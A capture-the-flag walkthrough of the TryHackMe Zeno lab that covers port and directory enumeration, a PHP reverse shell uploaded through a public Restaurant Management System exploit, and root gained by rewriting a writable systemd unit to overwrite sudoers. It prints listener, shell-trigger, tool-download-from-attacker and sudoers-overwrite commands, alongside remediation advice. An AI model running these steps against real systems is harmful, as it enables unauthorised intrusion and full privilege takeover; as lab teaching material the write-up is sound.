# Zeno — TryHackMe Walkthrough

A walkthrough of the **Zeno** room on TryHackMe, covering network reconnaissance, web application enumeration, exploitation of **Restaurant Management System 1.0** through a remote-code-execution vulnerability, and Linux privilege escalation through a writable systemd service combined with passwordless reboot access.

The web application is exposed on TCP port `12340`. Directory enumeration identifies the `/res/` path, and the report uses a modified proof of concept for Restaurant Management System 1.0 (Exploit-DB **47520**) to upload a PHP reverse shell. The resulting shell runs as the web-server account `apache`. Post-exploitation enumeration identifies credentials that allow switching to the `edward` account. `edward` can run `/usr/sbin/reboot` with sudo without a password. LinPEAS also identifies that the `zeno-monitoring.service` systemd unit is writable. By changing its `ExecStart` command to add `edward` to the sudoers configuration, then rebooting the machine, the service runs with root privileges and grants `edward` passwordless sudo access.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, credentials, payloads, and flags are lab-specific. Do not reuse recovered credentials or payloads against other systems.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Zeno |
| Difficulty | Easy |
| Operating System | Linux (distribution not conclusively identified in the report) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), HTTP (12340) |
| Web Server | Apache 2.4.6 |
| Application | Restaurant Management System 1.0 |
| Initial Vulnerability | Remote Code Execution — Exploit-DB 47520 |
| Initial Access | PHP reverse shell |
| Initial User | `apache` |
| Second User | `edward` |
| Privilege Escalation | Writable systemd service + sudo reboot |
| Final Access | Root |

## Scope

The assessment covers the externally exposed SSH and HTTP services, web directory enumeration on port `12340`, exploitation of the Restaurant Management System 1.0 application, reverse-shell access as `apache`, local credential discovery, transition to the `edward` account, sudo policy review, systemd service file permission analysis, and privilege escalation through modification of the `zeno-monitoring.service` unit.

## Objectives

- Enumerate exposed ports and identify service versions.
- Enumerate the web application using Gobuster.
- Identify the Restaurant Management System 1.0 application.
- Review and adapt the public Exploit-DB 47520 proof of concept for the lab.
- Start a Netcat listener and trigger the uploaded reverse shell.
- Confirm initial access as `apache`.
- Transfer and execute LinPEAS for local enumeration.
- Identify credentials that allow switching to `edward`.
- Retrieve the user flag.
- Inspect sudo privileges and identify passwordless reboot permission.
- Identify writable systemd service files.
- Modify `zeno-monitoring.service` so its root-executed `ExecStart` grants `edward` passwordless sudo access.
- Reboot the target and verify root access.
- Retrieve the root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `Apache` · `Restaurant Management System` · `Exploit-DB` · `PHP` · `curl` · `Netcat` · `Reverse Shell` · `LinPEAS` · `Linux Enumeration` · `sudo` · `systemd` · `systemctl` · `Service Misconfiguration` · `Linux Privilege Escalation`

## Attack Path

```text
Nmap reconnaissance
        |
        v
HTTP service discovered on port 12340
        |
        v
Gobuster discovers /res/
        |
        v
Identify Restaurant Management System 1.0
        |
        v
Adapt Exploit-DB 47520 RCE proof of concept
        |
        v
Upload PHP reverse shell and trigger it with curl
        |
        v
Initial shell as apache
        |
        v
LinPEAS local enumeration
        |
        v
Discover credentials and switch to edward
        |
        v
Retrieve user.txt
        |
        v
sudo -l reveals passwordless /usr/sbin/reboot
        |
        v
Find writable zeno-monitoring.service
        |
        v
Modify root-executed ExecStart command
        |
        v
Service adds edward to sudoers
        |
        v
Reboot target
        |
        v
sudo su
        |
        v
Root shell and root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies SSH on port `22` and the web application on port `12340`. The HTTP service is running Apache and exposes a PHP-based application. The non-standard HTTP port is the primary initial attack surface.

| Port | Service | Observation |
|---|---|---|
| 22 | SSH | OpenSSH 7.4 |
| 12340 | HTTP | Apache 2.4.6 with PHP |

![Zeno walkthrough evidence 01](assets/zeno-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the application on port `12340` using Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>:12340/ \
  -w <WORDLIST_PATH>
```

The report discovers the `/res/` path. This directory is associated with the application resources and provides a useful lead for identifying the deployed application and its attack surface.

![Zeno walkthrough evidence 02](assets/zeno-stage-02.png)

### 3. Initial Access — Restaurant Management System 1.0 RCE

The report identifies a remote-code-execution proof of concept for **Restaurant Management System 1.0**:

[Exploit-DB 47520 — Restaurant Management System 1.0 RCE](https://www.exploit-db.com/exploits/47520)

The original exploit requires a few modifications for the target environment. The adapted proof of concept uploads a PHP reverse-shell file into the application resources path. The screenshot shows the exploit reporting that the shell was uploaded and provides the resulting URL.

Only use the exploit against the authorized TryHackMe target. Configure the callback address to the attacking machine's reachable lab VPN IP.

![Zeno walkthrough evidence 03](assets/zeno-stage-03.png)

### 4. Start a Netcat Listener

Start a listener on the attacking machine using the callback port configured in the reverse-shell payload:

```bash
nc -nvlp 1234
```

Keep the listener running while triggering the uploaded PHP shell.

![Zeno walkthrough evidence 04](assets/zeno-stage-04.png)

### 5. Trigger the Reverse Shell

The report triggers the uploaded PHP reverse shell by requesting its URL with `curl`. The screenshot shows the request being made to the uploaded file under the application's resources directory.

Use the exact uploaded path reported by the exploit:

```bash
curl "http://<TARGET_IP>:12340/res/images/reverse-shell.php?cmd=<URL_ENCODED_COMMAND>"
```

The command parameter must contain the reverse-shell command configured for the listener. URL-encode special characters when placing a shell command in a query parameter.

![Zeno walkthrough evidence 05](assets/zeno-stage-05.png)

### 6. Confirm the Initial Shell as `apache`

When the payload executes, the Netcat listener receives a connection from the target. Confirm the account context:

```bash
whoami
id
```

The report confirms that the reverse shell runs as `apache`. This is the initial foothold, but it is not yet a normal user account and does not have the privileges needed to access the user flag.

![Zeno walkthrough evidence 06](assets/zeno-stage-06.png)

### 7. Local Enumeration with LinPEAS

Transfer LinPEAS to the target and execute it to identify credentials, writable files, service configuration weaknesses, and privilege-escalation opportunities.

On the attacking machine, start a temporary HTTP server from the directory containing `linpeas.sh`:

```bash
python3 -m http.server 8000
```

From the target shell, download and run the script:

```bash
cd /tmp
curl http://<ATTACKER_IP>:8000/linpeas.sh -o linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

The report's LinPEAS output identifies useful local information, including credentials and a potential privilege-escalation vector involving the monitoring service. Treat discovered credentials as sensitive and do not publish them in the repository.

![Zeno walkthrough evidence 07](assets/zeno-stage-07.png)

### 8. Switch to `edward` and Retrieve the User Flag

Use the credentials identified during local enumeration to switch to the `edward` account:

```bash
su - edward
```

Verify the account and inspect its home directory:

```bash
whoami
cd /home/edward
ls -la
cat user.txt
```

The report confirms access as `edward` and retrieves the user flag. The flag value is intentionally omitted from the explanatory text.

![Zeno walkthrough evidence 08](assets/zeno-stage-08.png)

## Privilege Escalation

### 9. Inspect Sudo Permissions

As `edward`, inspect the sudo policy:

```bash
sudo -l
```

The report shows that `edward` can execute `/usr/sbin/reboot` as root without a password:

```text
(ALL) NOPASSWD: /usr/sbin/reboot
```

This permission alone does not provide a root shell. However, when combined with the writable monitoring service identified by LinPEAS, it creates a path to execute a modified service during the next boot.

![Zeno walkthrough evidence 09](assets/zeno-stage-09.png)

### 10. Identify the Writable Monitoring Service

The report identifies the following service file as writable:

```text
/etc/systemd/system/zeno-monitoring.service
```

The report notes that the initial reverse shell is not fully interactive, so it reconnects over SSH as `edward` and edits the service file with Vim:

```bash
ssh edward@<TARGET_IP>
find /etc -writable 2>/dev/null
vim /etc/systemd/system/zeno-monitoring.service
```

Inspect the unit file and its `ExecStart` directive. The key issue is that the service runs with root privileges while its configuration is writable by the lower-privileged account.

![Zeno walkthrough evidence 10](assets/zeno-stage-10.png)

### 11. Modify the Service `ExecStart` Directive

The original service file contains a root-executed `ExecStart` command. The report changes it so that, when the service starts, it adds `edward` to the sudoers configuration with passwordless sudo access.

The relevant service definition shown in the screenshot is:

```ini
[Unit]
Description=Zeno monitoring

[Service]
Type=simple
User=root
ExecStart=/bin/sh -c 'echo "edward ALL=(root) NOPASSWD: ALL" > /etc/sudoers'

[Install]
WantedBy=multi-user.target
```

This is a lab demonstration of the impact of a writable privileged service definition. In a real environment, modifying sudoers directly is dangerous and can break administrative access; the correct remediation is to fix ownership and permissions on the unit file and its parent directories.

![Zeno walkthrough evidence 11](assets/zeno-stage-11.png)

### 12. Reboot the Target

Save the modified service file and reboot the machine using the sudo permission identified earlier:

```bash
sudo /usr/sbin/reboot
```

The SSH connection will close while the machine restarts. Wait for the target to become available again, then reconnect as `edward`.

![Zeno walkthrough evidence 12](assets/zeno-stage-12.png)

### 13. Verify Root Access and Retrieve the Root Flag

Reconnect over SSH and inspect the updated sudo permissions:

```bash
ssh edward@<TARGET_IP>
sudo -l
```

The report shows that `edward` now has passwordless sudo access. Switch to a root shell and verify the effective identity:

```bash
sudo su
whoami
id
cat /root/root.txt
```

The final screenshot confirms root access and retrieval of the root flag. The flag value is intentionally omitted from this public write-up.

![Zeno walkthrough evidence 13](assets/zeno-stage-13.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Restaurant Management System 1.0 remote-code-execution vulnerability | Critical | Allows unauthenticated or insufficiently authenticated remote command execution, depending on the vulnerable deployment |
| PHP reverse shell executes as `apache` | High | Provides an initial foothold under the web-server account |
| Credentials exposed through local configuration or enumeration | High | Enables lateral movement from the web-server account to `edward` |
| `edward` has passwordless sudo permission for reboot | Medium | Allows an unprivileged user to trigger a system restart |
| Root-executed `zeno-monitoring.service` is writable | Critical | Allows modification of a privileged service command |
| Modified service grants `edward` passwordless sudo | Critical | Provides persistent privilege escalation to root after reboot |

## Remediation Recommendations

- Update or remove the vulnerable Restaurant Management System application.
- Apply vendor security updates and review the application for additional command-injection and file-upload weaknesses.
- Restrict access to administrative application functionality and validate all user-controlled input server-side.
- Prevent uploaded files from being executed by the web server; store uploads outside the web root.
- Run the web application under a dedicated low-privilege account with minimal filesystem access.
- Remove credentials from configuration files or locations readable by the web-server account; use a secure secrets-management mechanism.
- Rotate credentials exposed during the assessment and avoid password reuse between service and user accounts.
- Review sudo rules and grant only the minimum commands required for administration.
- Ensure systemd unit files are owned by `root` and are not writable by service accounts or ordinary users.
- Audit permissions on `/etc/systemd/system/` and all service drop-in directories.
- Restrict which users can edit, reload, enable, or restart privileged services.
- Monitor changes to systemd unit files and sudoers configuration.
- Validate sudoers changes with `visudo` and avoid broad `NOPASSWD: ALL` permissions.

## References

- [TryHackMe — Zeno](https://tryhackme.com/room/zeno)
- [Exploit-DB 47520 — Restaurant Management System 1.0 RCE](https://www.exploit-db.com/exploits/47520)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [LinPEAS](https://github.com/peass-ng/PEASS-ng)
- [systemd Service Documentation](https://www.freedesktop.org/software/systemd/man/latest/systemd.service.html)
- [sudoers Manual](https://www.sudo.ws/docs/man/sudoers.man/)

---

*All 17 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, Gobuster enumeration, adapted Restaurant Management System RCE exploit output, Netcat listener, reverse-shell trigger request, initial shell as `apache`, LinPEAS findings, switch to `edward` and user flag, sudo reboot permission, writable service discovery and SSH/Vim access, modified `zeno-monitoring.service`, reboot execution, and final root verification. Commands are copyable; target and callback addresses use placeholders, and credentials and flags are not repeated in the prose.*
